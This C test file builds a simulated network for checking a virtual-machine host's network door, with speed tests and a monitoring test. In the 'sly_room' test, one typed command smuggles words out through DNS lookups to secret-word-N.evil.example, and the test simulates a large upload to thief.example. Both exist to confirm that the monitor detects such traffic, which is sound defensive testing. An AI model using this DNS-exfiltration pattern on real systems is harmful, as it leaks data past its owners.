// world.c: a tiny pretend internet, for test/rooms/net.sh. It stands where Golem stands on a real PC (golem/open/mantle.c, carry_packets), and gets the door's packets (mantle/web/log.c).
// In it: a home network (we're 192.168.1.50, the box is 192.168.1.1 and knows names), and one computer out in the world, 203.0.113.80, called page.example, and example.com too (and en.wikipedia.org: the browser's room asks for that name to find out if there's internet):
//   port 80 a web server ("/" a short page, "/big" 200000 bytes)   port 9 takes everything   port 7 says loose messages (UDP) back   any other port: refused
//   "/many" 1000000 bytes. The web server is as careful as a real one: it begins with ten packets, sends more with each answer, and never more than the door said it has room for.
// Every LOSE-th packet gets lost on the way, in both directions, as in real life (LOSE=0: none). "strangers" counts packets that should never have come out of the door.
// FAR: so many thousandths of a second pass before an answer is here, and then packets come in one after the other, 2 million bytes a second (0: everything at once, at once).
// LOOK: so many millionths of a second Golem waits when nothing is there (5000: as it was before 24 December, with Wi-Fi and with a phone; 0: it only looks).
#ifndef NEWCARD
#define NEWCARD 0
#endif
#ifndef LOSE
#define LOSE 23
#endif
#ifndef FAR
#define FAR 0
#endif
#ifndef LOOK
#define LOOK 0
#endif
enum { WQ = 512 };
static u8 wq[WQ][1520]; static u64 wq_n[WQ], wq_due[WQ], wq_last, wq_most, w_looks, w_given, w_acks, wq_in, wq_out, w_count, w_lost, strangers, w_opened;
static struct { u64 on, port, dport, seq, ack, una, size, n, got, fin, when, what, room, wide, dare, dup, mend, top; u8 ask[3000]; } W[40];
static u64 w_sum(u8*p,u64 n,u64 s){return door_sum_end(door_sum(p,n,s));}
static u64 w_lose(void){w_count++; if(LOSE&&w_count%LOSE==0){w_lost++;return 1;}return 0;}
static void w_ip(u64 kind,u64 from,u8*b,u64 n){ if(w_lose()||wq_in-wq_out>=WQ)return; if(FAR){u64 t=ticks()+ticks_ms*FAR; if(t<wq_last+ticks_ms*n/2000)t=wq_last+ticks_ms*n/2000; wq_last=t; wq_due[wq_in%WQ]=t;} u8*f=wq[wq_in%WQ]; copy(f,(u8*)"\x02\x01\x01\x01\x01\x01\x02\x09\x09\x09\x09\x09\x08\x00",14); u8*p=f+14; fill(p,0,20); p[0]=0x45; net_two_put(p+2,n+20); p[8]=50; p[9]=kind; net_four_put(p+12,from); net_four_put(p+16,0xc0a80132); net_two_put(p+10,w_sum(p,20,0)); copy(p+20,b,n); wq_n[wq_in%WQ]=n+34; wq_in++; if(wq_in-wq_out>wq_most)wq_most=wq_in-wq_out; }
// "/site" is a page as they are today, with a picture and a link to "/two": for the browser (test/rooms/browser)
static u8 *w_site="HTTP/1.0 200 OK\r\nContent-Type: text/html\r\n\r\n<!DOCTYPE html><html><head><title>A page from far away</title><style>body{background:#fff;font-family:sans-serif;margin:30px} .box{float:right;width:260px;border:2px solid #264;background:#efe;padding:12px} h1{color:#264}</style></head><body><div class=box>A box at the right, with a border.</div><h1>A page from far away</h1><p>It came through the door. <b>Bold</b>, <i>slanted</i>, and Hindi: &#2344;&#2350;&#2360;&#2381;&#2340;&#2375;.</p><p><img src=\"data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAMgAAABkCAIAAABM5OhcAAABKElEQVR42u3cuxGAIBRFQSoxJrYcirAmy7ErbcGA4fPezpwKYEO4pbZb6l5xBAJLYAksCSyBJbAksASWwJLAytv71D+Bpc6kFuEFVkxS03mBFVzVLFtgBSc1ixdYWVQNtgVWIlUjbYEFFlhU7WMLrHSqxtgCCyywqNrHFlhggUXVPrbAAgsssMASWC4VLLDAAktgCSywwAJLYAkssMACS2DJ6wawwAJLXpAKLLDY8ktH/hUKLLDYst0gazOyjwUWWxb9ZINUVpPBUrPzLrAksASWwJLAElgCSwJLYAksCSyBJbAksASWwJLAElgKCeu4Tql7YAksgSWwnILAElgCSwJLYAksCSyBJbAksASWwJLAElgCSwJLYAksCSyBJbAksASWwJLA0mJ9kqVCV8rEXiYAAAAASUVORK5CYII=\"></p><p style=\"font-size:40px\"><a href=\"/two\">The next page</a></p></body></html>";
static u8 *w_two="HTTP/1.0 200 OK\r\nContent-Type: text/html\r\n\r\n<!DOCTYPE html><html><head><title>Page two</title></head><body style=\"background:#264;color:#fff;font-family:sans-serif;margin:60px\"><h1>Page two</h1><p>The mouse was clicked on the link.</p></body></html>";
static u8 w_byte(u64 i){ return (u8)('a'+i%26+(i/4096)%3); }
static u8 *w_page="HTTP/1.0 200 OK\r\nContent-Length: 50\r\n\r\nThis page came through the door. Greetings, World\r\n";
static void w_tcp(u64 c,u64 flags,u64 seq,u64 at,u64 n){ static u8 b[1500]; fill(b,0,20); net_two_put(b,W[c].dport); net_two_put(b+2,W[c].port); net_four_put(b+4,seq); net_four_put(b+8,W[c].ack); b[12]=80; b[13]=flags; net_two_put(b+14,40000);
 u8 *h="HTTP/1.0 200 OK\r\nContent-Length: 200000\r\n\r\n"; u64 hl=length(h); int big=W[c].what==1||W[c].what==4; if(W[c].what==4){h="HTTP/1.0 200 OK\r\nContent-Length: 1000000\r\n\r\n"; hl=length(h);}u8 *text=W[c].what==2?w_site:W[c].what==3?w_two:w_page;
 for(u64 i=0;i<n;i++){u64 k=at+i; b[20+i]=big?(k<hl?h[k]:w_byte(k-hl)):text[k];} net_two_put(b+16,inner_sum(6,0xcb007150,0xc0a80132,b,20+n)); w_ip(6,0xcb007150,b,20+n);}
// w_yes: "yes, come". If the door said that its numbers for room count in bigger steps, we may do so too (ours: 1).
static void w_yes(u64 c){ static u8 b[24]; fill(b,0,24); net_two_put(b,W[c].dport); net_two_put(b+2,W[c].port); net_four_put(b+4,1000); net_four_put(b+8,W[c].ack); b[12]=W[c].wide?96:80; b[13]=T_SYN|T_ACK; net_two_put(b+14,40000); u64 n=20; if(W[c].wide){b[20]=1;b[21]=3;b[22]=3;b[23]=0;n=24;} net_two_put(b+16,inner_sum(6,0xcb007150,0xc0a80132,b,n)); w_ip(6,0xcb007150,b,n);}
// w_piece: the piece that begins at number "seq" (or the goodbye): the answer is where the next one begins.   w_go: what may be sent now.   w_beat: nothing was confirmed for long: from there again, and carefully.
static u64 w_piece(u64 c,u64 seq){ u64 at=seq-1001; if(at>W[c].size)return seq; if(at==W[c].size){w_tcp(c,T_FIN|T_ACK,seq,0,0);return seq+1;} u64 n=W[c].size-at; if(n>1300)n=1300; w_tcp(c,T_ACK,seq,at,n); return seq+n; }
static void w_go(u64 c){ if(!W[c].on||!W[c].size)return; u64 may=W[c].room<W[c].dare?W[c].room:W[c].dare; for(int k=0;k<200&&W[c].seq-W[c].una+1300<=may;k++){ u64 next=w_piece(c,W[c].seq); if(next==W[c].seq)break; W[c].seq=next; } if(W[c].seq>W[c].top)W[c].top=W[c].seq; }
static void w_beat(void){ for(u64 c=0;c<40;c++) if(W[c].on&&W[c].seq!=W[c].una&&door_ms()-W[c].when>400+20*FAR){ W[c].when=door_ms(); if(W[c].una==1000)w_yes(c); else {W[c].seq=W[c].una; W[c].dare=2600; W[c].mend=0; if(W[c].room<1300)W[c].room=1300; w_go(c);} } }
static void w_hears(u8*f,u64 n){
 if(net_two(f+12)!=0x800)return; if(!ip_good(f,n)||in_from!=0xc0a80132){strangers++;return;} u64 kind=in_kind,to=in_to,size=in_size; u8*p=in_at;
 if(kind==17&&to==0xc0a80101&&net_two(p+2)==53){ if(w_lose())return; static u8 a[600]; u8*d=p+8; u64 q=size-8-12; copy(a+8,d,12+q); net_two_put(a,53); net_two_put(a+2,net_two(p)); a[8+2]=0x81; a[8+3]=0x80; u64 k=8+12+q; u64 ip=0,ip2=0; ask_read(d+12,q);
  if(same(ask_name_,(u8*)"page.example")||same(ask_name_,(u8*)"example.com")||same(ask_name_,(u8*)"en.wikipedia.org"))ip=0xcb007150; if(same(ask_name_,(u8*)"home.example"))ip=0xc0a80101; if(!ip)a[8+3]=0x83; else{a[8+7]=1; copy(a+k,(u8*)"\xc0\x0c\x00\x01\x00\x01\x00\x00\x00\x3c\x00\x04",12); net_four_put(a+k+12,ip); k+=16;}
  net_two_put(a+4,k); net_two_put(a+6,0); w_ip(17,0xc0a80101,a,k); return; }
 if(to>>8!=0xcb0071){strangers++;return;} if(w_lose())return; if(to!=0xcb007150)return;
 if(kind==17){ static u8 e[1500]; copy(e,p,size); copy(e,p+2,2); copy(e+2,p,2); net_two_put(e+6,0); if(net_two(p+2)==7||net_two(p+2)==69||net_two(p+2)==123)w_ip(17,to,e,size); return; }
 if(kind!=6){strangers++;return;} u64 sp=net_two(p),dp=net_two(p+2),fl=p[13],sq=net_four(p+4),ak=net_four(p+8); u64 hd=(p[12]>>4)*4; u64 c=0; if(inner_sum(6,in_from,in_to,p,size)){strangers++;return;}
 for(c=0;c<40;c++)if(W[c].on&&W[c].port==sp&&W[c].dport==dp)break;
 if(c==40){ if(fl!=T_SYN){return;} static u8 r[20]; if(dp!=80&&dp!=9&&dp!=7777){fill(r,0,20);net_two_put(r,dp);net_two_put(r+2,sp);net_four_put(r+8,sq+1);r[12]=80;r[13]=T_RST|T_ACK;net_two_put(r+16,inner_sum(6,to,0xc0a80132,r,20));w_ip(6,to,r,20);return;}
  for(c=0;c<40;c++)if(!W[c].on)break; if(c==40){for(c=0;c<40;c++)if(W[c].fin)break; if(c==40)return;} fill((u8*)&W[c],0,sizeof W[c]); W[c].on=1;W[c].port=sp;W[c].dport=dp;W[c].ack=(sq+1)&0xffffffff;W[c].una=1000;W[c].seq=1001;W[c].when=door_ms();W[c].dare=13000;W[c].room=net_two(p+14); for(u64 k=20;k+2<hd&&p[k];k+=p[k]==1?1:p[k+1]?p[k+1]:1)if(p[k]==3){W[c].wide=p[k+2]+1;break;} w_opened++;w_yes(c);return;}
 if(fl&T_RST){W[c].on=0;return;} if(fl&T_SYN){w_yes(c);return;} u64 bigger=W[c].room; W[c].room=net_two(p+14)<<(W[c].wide?W[c].wide-1:0); if(size==hd)w_acks++; bigger=W[c].room!=bigger;
 if(ak>W[c].una&&ak<=(W[c].top>W[c].seq?W[c].top:W[c].seq)){ if(W[c].dare<400000)W[c].dare+=ak-W[c].una; W[c].una=ak; if(W[c].seq<ak)W[c].seq=ak; W[c].when=door_ms(); W[c].dup=0; if(W[c].mend){ if(ak<W[c].mend)w_piece(c,ak); else W[c].mend=0; } }
 else if(ak==W[c].una&&size==hd&&!bigger&&W[c].seq!=ak&&W[c].size&&!(fl&T_FIN)){ if(++W[c].dup==3&&!W[c].mend){ W[c].mend=W[c].seq; W[c].dare=W[c].dare/2<2600?2600:W[c].dare/2; w_piece(c,ak); } }
 u64 m=size-hd; if(m||fl&T_FIN){ if(sq==W[c].ack){ W[c].ack=(sq+m)&0xffffffff; for(u64 i=0;i<m&&dp==80&&W[c].n<2990;i++)W[c].ask[W[c].n++]=p[hd+i]; W[c].got+=m; if(fl&T_FIN){W[c].ack++;W[c].fin=1; if(dp==9&&!W[c].size){W[c].size=0;w_tcp(c,T_ACK|T_FIN,W[c].seq,0,0);W[c].seq++;}} } w_tcp(c,T_ACK,W[c].seq,0,0); }
 if(dp==80&&!W[c].size&&W[c].n>4&&same_bytes(W[c].ask+W[c].n-4,(u8*)"\r\n\r\n",4)) {u8*q=W[c].ask;W[c].what=starts(q,(u8*)"GET /big")?1:starts(q,(u8*)"GET /many")?4:starts(q,(u8*)"GET /site")?2:starts(q,(u8*)"GET /two")?3:0;u64 h=W[c].what;W[c].size=h==4?1000000+length((u8*)"HTTP/1.0 200 OK\r\nContent-Length: 1000000\r\n\r\n"):h==1?200000+length((u8*)"HTTP/1.0 200 OK\r\nContent-Length: 200000\r\n\r\n"):h==2?length(w_site):h==3?length(w_two):length(w_page);}
 w_go(c); if(W[c].fin&&W[c].una==W[c].seq)W[c].fin=2; }
static u64 world(u64 h,u64 n,u64 c,u64 d,u64 e,u64 f,u64 g,u64 i,u64 j,u64 k){ u64 what=get64(n); u8*p=(u8*)get64(n+8); u64 size=get64(n+16); if(h!=CARRY)return 0;
 if(what==1||what==6){put64(n+24,0xc0a80132);put64(n+32,0xc0a80101);put64(n+40,0xc0a80101);copy((u8*)n+48,(u8*)"\x02\x01\x01\x01\x01\x01\x02\x09\x09\x09\x09\x09",12);return 1;}
 if(what==2){w_hears(p,size);return 1;}
 w_beat(); u64 t0=ticks(); w_looks++; while(wq_in==wq_out||(FAR&&ticks()<wq_due[wq_out%WQ])){ if((ticks()-t0)*1000>=ticks_ms*LOOK)return 0; } u64 m=wq_n[wq_out%WQ]; copy(p,wq[wq_out%WQ],m); put64(n+16,m); wq_out++; w_given++; return 1; }
static u64 w_clock(u64 t,u64 b,u64 c,u64 d,u64 e,u64 f,u64 g,u64 h,u64 i,u64 j){ u64 s=0; if(ticks_ms)s=ticks()/ticks_ms/1000; fill((u8*)t,0,16); put16(t,2026); u8*p=(u8*)t; p[2]=12; p[3]=24;
#ifdef HASDISK
 put16(t,2020); p[2]=1; p[3]=HASDAY;      // (a system that was installed on this bench: there it began on 1 January 2020. Its time goes on from there: a jump of years, and Windows XP thinks its 30 days without a key are over)
#endif
 p[4]=12+s/3600; p[5]=s/60%60; p[6]=s%60; return 0; }
// net_room: a room with a Linux that has a driver for the card, once with the internet and once without. The Linux tries things by itself, and says how they went.
static u64 net_room(u64 may,u64 seconds){
 watch_start(); door_golem=(u64)world; put64((u64)may_next+MA_INTERNET,may); put64((u64)may_next+MA_NEW_CARD,NEWCARD); if(MEGA)room_wants=(u64)MEGA<<20; if(!disk_start((u8*)(DISK[0]?DISK:"linux"))){room_end();return 0;} may_default(); said_size=0;
 for(u64 i=0;i<seconds*10&&!linux_said((u8*)"NETTEST IS OVER");i++){room_run(100);if(ended!=E_HUNG)break;} show_n(said,said_size); show((u8*)"\n");
 u64 went=linux_said((u8*)"NETTEST IS OVER"); if(!went){how_it_ended();show_screen();} went=went&&linux_said((u8*)"NO CARD HERE")!=may; if(may){room_pause(); show_n((u8*)extra(L_TEXT),log_size()); show((u8*)"kept on the pendrive: "); show_number(net_is(L_KEPT)==log_size()); { u8*l=(u8*)extra(L_TEXT); for(u64 i=0;i+9<log_size();i++) if(same_bytes(l+i,(u8*)"(it stopp",9)) went=0; } show((u8*)"\n"); if(!room_wake())went=0;} room_pause(); if(may)door_show();
 if(may){ said_size=0; u64 ok=save_room()&&load_room()&&room_wake(); for(u64 i=0;ok&&i<200&&!linux_said((u8*)"AGAIN 5");i++)room_run(100); ok=ok&&linux_said((u8*)"AGAIN 5"); show((u8*)"saved, loaded, and on the internet again: "); show_number(ok); show((u8*)"\n"); went=went&&ok; room_pause(); }
 show((u8*)"pretend world: packets "); show_number(w_count); show((u8*)", lost "); show_number(w_lost); show((u8*)", connections "); show_number(w_opened); show((u8*)", strangers "); show_number(strangers); show((u8*)", cut by the newer card "); show_number(card_cuts); show((u8*)"\n");
 if(room_wake())room_run(300);else went=0; room_end(); return went&&!strangers; }

#define BIG_SUM "50c0c89794ed7fa5fefe8a0c8330d3ba"
#define MANY_SUM "310d85ab3d75ec4e86eaf34451e785f4"
#define SIX_SUM "6847e411261ca1c0845c63cbece6779a"
// net_speed: NET=5: how fast is it? The Linux that we ship fetches things, and the time is measured from outside, from the typed command to its last word. Then: how well does the room rest while a connection is open?
static u64 speed_try(u8 *name,u8 *words,u8 *right){
 u64 looks=w_looks,given=w_given,acks=w_acks,lost=w_lost; wq_most=0; said_size=0; type_in((u8*)"clear;"); type_in(words); type_in((u8*)";echo DONE>/dev/ttyS0\r"); u64 t=door_ms(); while(!linux_said((u8*)"DONE")&&door_ms()-t<(u64)LONG*1000){alarm_clock(60);room_run(5);if(ended!=E_HUNG)break;}
 t=door_ms()-t; u64 ok=linux_said((u8*)"DONE")&&(!right||linux_said(right)); show((u8*)(ok?"SPEED ok ":"SPEED NO ")); show(name); show((u8*)": "); show_number(t); show((u8*)" ms, looks "); show_number(w_looks-looks); show((u8*)", packets in "); show_number(w_given-given); show((u8*)", answers without anything in them "); show_number(w_acks-acks); show((u8*)", lost "); show_number(w_lost-lost); show((u8*)", most waiting at once "); show_number(wq_most); show((u8*)"\n"); if(!ok)show_n(said,said_size); return ok; }
static void speed_rest(u8 *name,u64 ms){ u64 r=rest_ticks,t=ticks(),looks=w_looks; u64 end=t+ms*ticks_ms; while(ticks()<end){alarm_clock(60);room_run((end-ticks())/ticks_ms+1);} t=ticks()-t; show((u8*)"REST "); show(name); show((u8*)": rests "); show_number((rest_ticks-r)*1000/t); show((u8*)" of 1000, looks a second "); show_number((w_looks-looks)*1000/ms); show((u8*)"\n"); }
static u64 net_speed(void){
 watch_start(); door_golem=(u64)world; link_most=100000; link_starts(); if(!link_room(1,0))return 0; u64 ok=1;
 ok&=speed_try((u8*)"a small page",(u8*)"wget -q -O - http://page.example/ >/dev/ttyS0",(u8*)"Greetings");
 ok&=speed_try((u8*)"the same again",(u8*)"wget -q -O - http://page.example/ >/dev/ttyS0",(u8*)"Greetings");
 ok&=speed_try((u8*)"200000 bytes",(u8*)"wget -q -O /tmp/a http://page.example/big;md5sum /tmp/a>/dev/ttyS0",(u8*)BIG_SUM);
 ok&=speed_try((u8*)"1000000 bytes",(u8*)"wget -q -O /tmp/a http://page.example/many;md5sum /tmp/a>/dev/ttyS0",(u8*)MANY_SUM);
 ok&=speed_try((u8*)"a page with six pictures, all at once",(u8*)"for i in 1 2 3 4 5 6;do wget -q -O /tmp/$i http://page.example/big& done;wait;md5sum /tmp/[1-6]>/tmp/s;cat /tmp/s>/dev/ttyS0;md5sum /tmp/s>/dev/ttyS0",(u8*)SIX_SUM);
 ok&=speed_try((u8*)"200000 bytes out",(u8*)"dd if=/dev/zero bs=1000 count=200|nc 203.0.113.80 9",0); u64 got=0; for(u64 c=0;c<40;c++)if(W[c].dport==9&&W[c].got>got)got=W[c].got; if(got!=200000){show((u8*)"SPEED NO only "); show_number(got); show((u8*)" arrived\n"); ok=0;}
 speed_rest((u8*)"with no connection",3000);
 said_size=0; type_in((u8*)"(sleep 9999)|nc 203.0.113.80 7777\r"); room_run(300);
 speed_rest((u8*)"shortly after something came",250); room_run(2000); speed_rest((u8*)"while a connection is open and silent",3000);
 room_pause(); show_n((u8*)extra(L_TEXT),log_size()); room_end(); show((u8*)"strangers "); show_number(strangers); show((u8*)"\n"); return ok&&!strangers; }

// sly_room: NET=7. "sly_has": how often did Eye hear this (0 = never)?   sly_size: and how many bytes in all.
static u64 sly_size; static u64 sly_has(u8*who,u8*did,u8*what){u64 n=0;sly_size=0;for(u64 i=0;i<get64(ears+EAR_COUNT);i++){u64 e=ear_at(i);if(same((u8*)e+E_WHO,who)&&same((u8*)e+E_DID,did)&&same((u8*)e+E_WHAT,what)){n+=get64(e+E_TIMES);sly_size+=get64(e+E_SIZE);}}return n;}
static u64 sly_ok; static void sly(u64 good_,u8*what){show((u8*)(good_?"SLY ok  ":"SLY NO  "));show(what);show((u8*)"\n");if(!good_)sly_ok=0;}
static u64 sly_room(void){
 u8*R1=(u8*)"room sly-one"; sly_ok=1; ears=(u64)take(EAR_FIRST+EAR_MOST*EAR_SIZE); ear_as((u8*)"mantle"); trying_what[0]=0; add(trying_what,(u8*)"linux sly one"); watch_start(); link_starts(); if(!link_room(1,0))return 0;
 copy(may_name(),(u8*)"sly one",8);
 type_in((u8*)"(echo hello; sleep 9999)|nc 203.0.113.80 7777 &\r"); room_run(5000); sly(sly_has(R1,(u8*)"called",(u8*)"203.0.113.80/7777")==1,(u8*)"a connection is there the moment it opens");
 for(int i=0;i<14;i++){alarm_clock(60);room_run(5000);} sly(sly_has(R1,(u8*)"gave to",(u8*)"203.0.113.80/7777")&&sly_size==6,(u8*)"it never ended, and what went there is known"); u64 open_=0; for(u64 c=0;c<DOOR_MOST;c++)if(e_is[c*2+1]==E_OPEN)open_++; sly(open_==1,(u8*)"(and it is still open)");
 said_size=0; type_in((u8*)"for i in 1 2 3 4 5 6 7 8 9;do wget -q -T 3 http://secret-word-$i.evil.example/;done;echo DONE>/dev/ttyS0\r"); for(int i=0;i<60&&!linux_said((u8*)"DONE");i++){alarm_clock(60);room_run(2000);}
 u64 n=sly_has(R1,(u8*)"looked up",(u8*)"evil.example"); sly(n>=9&&sly_size==n*26,(u8*)"words hidden in names: one line, with all letters that went out");
 u64 lines=get64(ears+EAR_COUNT); for(u64 i=0;i<5000;i++){u8 t[40];t[0]=0;add(t,(u8*)"noise");add_number(t,i,0);add(t,(u8*)".example");heard_place((u8*)"gave to",t,80,10);}
 sly(sly_has((u8*)"mantle",(u8*)"found noisy",(u8*)"room\\sly-one")==1,(u8*)"noise: the warning, once"); sly(get64(ears+EAR_COUNT)-lines<1010,(u8*)"noise doesn't push out the rest"); sly(sly_has(R1,(u8*)"gave to",(u8*)"many more")>3900&&sly_size>39000,(u8*)"what is put together is still added up");
 heard_place((u8*)"gave to",(u8*)"thief.example",443,900000); sly(sly_has(R1,(u8*)"gave to",(u8*)"thief.example/443")==1&&sly_size==900000,(u8*)"the big one behind the noise has its own line"); sly(sly_has(R1,(u8*)"gave to",(u8*)"203.0.113.80/7777"),(u8*)"and what came before the noise is still there");
 room_end(); u64 was=restarts; if(disk_start((u8*)"linux")){put64(room_note+NOTE_KIND,KIND_PC);for(int i=0;i<3;i++)bios_again();} sly(restarts==was+3&&sly_has((u8*)"mantle",(u8*)"restarted",(u8*)"room\\linux-sly-one")+sly_has((u8*)"mantle",(u8*)"restarted",(u8*)"room\\sly-one")==3,(u8*)"every restart is written down"); room_end();
 heard_question((u8*)"a.b.Evil.co.in"); heard_question((u8*)"x.abc.com"); heard_question((u8*)"localhost"); sly(heard_second((u8*)"co.in",2)&&!heard_second((u8*)"abc.com",3),(u8*)"main names");
 for(u64 i=0;i<get64(ears+EAR_COUNT);i++){u64 e=ear_at(i);if(starts((u8*)e+E_WHAT,(u8*)"noise"))continue;show((u8*)"EAR ");show((u8*)e+E_WHO);show((u8*)" / ");show((u8*)e+E_DID);show((u8*)" / ");show((u8*)e+E_WHAT);show((u8*)" / ");show_number(get64(e+E_SIZE));show((u8*)" x");show_number(get64(e+E_TIMES));show((u8*)"\n");}
 return sly_ok; }

// net_line_speed: NET=6: how fast is the door alone? Nobody is in the room: what comes is taken out at once, as mantle/trials/net.c does it. So the pretend PC's slowness doesn't count.
static u64 line_try(u8 *name,u8 *path,u64 many,u64 size){
 u64 looks=w_looks,given=w_given,acks=w_acks,lost=w_lost,opened=0,over=0,all=0,wrong=0,at[8]; wq_most=0; u64 t=door_ms();
 for(u64 q=0;q<many;q++){ if(!outer_ready())return 0; outer_connect(0xcb007150,80,HOME_ROOM,2000+w_opened*10+q); at[q]=0; }
 while(over<many&&door_ms()-t<60000){ net_beat(); over=0; u64 was=all;
  for(u64 c=0;c<many;c++){ u64 a=c*2,b=a+1; if(!e_is[b]||e_bye_in[b]&&!e_have[a]){over++;continue;} if(e_is[b]!=E_OPEN)continue;
   if(!c_out[c]){ e_is[a]=E_OPEN; u8*r=door_memory+b*RING; r[0]=0; add(r,(u8*)"GET "); add(r,path); add(r,(u8*)" HTTP/1.0\r\n\r\n"); e_have[b]=length(r); c_out[c]=e_have[b]; opened++; }
   u64 n=e_have[a]; u8*g=door_memory+a*RING; u64 hl=size-(size/100000)*100000; for(u64 i=0;i<n;i+=61){u64 k=at[c]+i; if(k>=hl&&g[(e_first[a]+i)%RING]!=w_byte(k-hl))wrong++;} at[c]+=n; all+=n; e_first[a]=(e_first[a]+n)%RING; e_have[a]-=n; e_next[a]=e_done[a]; e_alive[a]=door_ms(); e_tries[a]=0; e_when[a]=door_ms(); }
  if(all==was)pause(1); }
 t=door_ms()-t; u64 ok=all==many*size&&!wrong; for(u64 c=0;c<many;c++)if(e_is[c*2])door_ends(c,0);
 show((u8*)(ok?"SPEED ok ":"SPEED NO ")); show(name); show((u8*)": "); show_number(t); show((u8*)" ms, "); show_number(all); show((u8*)" bytes, wrong "); show_number(wrong); show((u8*)", looks "); show_number(w_looks-looks); show((u8*)", packets in "); show_number(w_given-given); show((u8*)", answers without anything in them "); show_number(w_acks-acks); show((u8*)", lost "); show_number(w_lost-lost); show((u8*)", most waiting at once "); show_number(wq_most); show((u8*)"\n"); return ok; }
static u64 net_line_speed(void){ watch_start(); door_golem=(u64)world; if(!nettest_begin())return 0; u64 ok=1;
 ok&=line_try((u8*)"200000 bytes",(u8*)"/big",1,200043); ok&=line_try((u8*)"1000000 bytes",(u8*)"/many",1,1000044); ok&=line_try((u8*)"six times 200000",(u8*)"/big",6,200043); nettest_end(); return ok&&!strangers; }
